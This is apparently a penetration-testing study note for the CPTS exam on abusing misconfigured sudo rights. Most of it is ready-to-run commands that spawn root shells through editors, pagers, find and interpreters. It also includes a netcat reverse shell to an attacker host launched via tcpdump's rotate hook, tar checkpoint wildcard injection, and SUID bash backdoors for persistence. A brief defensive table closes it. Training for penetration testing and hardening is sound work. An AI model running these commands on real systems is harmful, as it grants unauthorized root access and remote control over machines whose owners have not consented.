---
tags:
  - cpts
  - penetration-testing
  - "sudo-rights-abuse"
date: "{{DATE}}"
status: complete
difficulty: intermediate

---

# ⚡ Sudo Rights Abuse

> **🎯 Objective:** Identify and exploit misconfigured sudo entries to escalate privileges.

---

## 📋 Overview

Sudo privilege misconfigurations allow users to execute commands as root or other users, often providing direct privilege escalation vectors through GTFOBins exploitation.

**Key Concepts:**
- Sudo permissions
- GTFOBins
- Privilege Escalation

---

## 🔍 Phase 1: Discovery & Enumeration

### Initial Reconnaissance
```bash
sudo -l
```

### Service-Specific Enumeration
```bash
cat /etc/sudoers
ls -la /etc/sudoers.d/
```

### High-Value Targets to Search For

| File/Artifact | Why It Matters |
|---|---|
| `/etc/sudoers` | Main sudo configuration file |
| `/etc/sudoers.d/*` | Additional sudo configurations |

> [!TIP] Keyword Search Strategy
> Always grep for these keywords in downloaded files:
> ```text
> password | passwd | pwd | secret | token | key | credential
> conn | connect | auth | login | admin | root | backup
> ```

---

## 💥 Phase 2: Vulnerability Identification

### Common Findings Matrix

| Finding | Impact | Severity |
|---|---|---|
| NOPASSWD entries in sudoers file | Immediate privilege escalation | High |
| Wildcard permissions in sudo commands | Full system access | Critical |
| Text editors with root privileges | Direct shell access | High |
| Interpreters (python, perl) with root privileges | Full system access | Critical |

### Misconfiguration Checklist
- [ ] NOPASSWD entries for common commands like `nano`, `vim`
- [ ] Wildcard permissions in sudo command paths
- [ ] Text editors with direct root shell access
- [ ] Interpreters (python, perl) with full system access

---

## ⚔️ Phase 3: Exploitation

### Attack Vector 1: Direct Shell Access via Text Editors
```bash
# nano exploit
sudo nano
Ctrl+R Ctrl+X
reset; bash 1>&0 2>&0

# vim exploit
sudo vim -c ':!/bin/bash'
```

### Attack Vector 2: Command Execution via System Tools
```bash
# find exploit
sudo find . -exec /bin/bash \; -quit

# less exploit
sudo less /etc/passwd
!/bin/bash
```

### Attack Vector 3: Interpreter Abuse
```bash
# python exploit
sudo python -c "import os; os.system('/bin/bash')"
sudo python3 -c "import os; os.system('/bin/bash')"

# perl exploit
sudo perl -e 'exec "/bin/bash";'
```

---

## 🧠 Phase 4: Post-Exploitation

### Privilege Escalation Paths
```bash
# tcpdump postrotate exploitation
cat > /tmp/.test << EOF
rm /tmp/f;mkfifo /tmp/f;cat /tmp/f|/bin/sh -i 2>&1|nc attacker_ip 443 >/tmp/f
EOF

chmod +x /tmp/.test
sudo tcpdump -ln -i eth0 -w /dev/null -W 1 -G 1 -z /tmp/.test -Z root
```

### Persistence & Lateral Movement
```bash
# Command injection in arguments
sudo /bin/cp /home/user/file1 /etc/
cp /bin/bash /tmp/rootbash; chmod u+s /tmp/rootbash

# Wildcard abuse in sudo
echo 'cp /bin/bash /tmp/rootbash; chmod +s /tmp/rootbash' > shell.sh
touch -- '--checkpoint=1'
touch -- '--checkpoint-action=exec=sh shell.sh'
```

---

## 🗺️ Exam Mental Model

```text
Sudo Rights Abuse -> Discovery & Enumeration -> Vulnerability Identification -> Exploitation -> Post-Exploitation
```

> [!SUCCESS] Sudo Rights Rule of Thumb
> Always check for NOPASSWD entries and wildcard permissions in sudo configurations.

---

## 🛡️ Defensive Perspective

| Attack | Detection | Mitigation |
|---|---|---|
| Direct shell access via text editors | Log file monitoring | Restrict editor commands to non-root users |
| Command execution via system tools | Intrusion detection systems (IDS) | Disable unnecessary sudo permissions |
| Interpreter abuse | Security audits | Use strict sudo configurations |

---

## 📚 Key Takeaways

> [!ABSTRACT] Must Remember
> 1. Check for NOPASSWD entries and wildcard permissions in `/etc/sudoers` and `/etc/sudoers.d/`.
> 2. Exploit text editors like `nano`, `vim`, and `less` to gain shell access.
> 3. Use interpreters like Python or Perl to execute arbitrary commands.

---

## 🔗 Related Topics

- [[Privilege-Escalation-Methods]]
- [[Sudo-Configuration-Best-Practices]]
- [[GTFOBins]]

---

## 🧪 Practice

- [ ] HTB Room: `sudo-rights-abuse`
- [ ] CTF Challenge: `sudo-exploit-challenge`
- [ ] Reproduce exploit manually without tools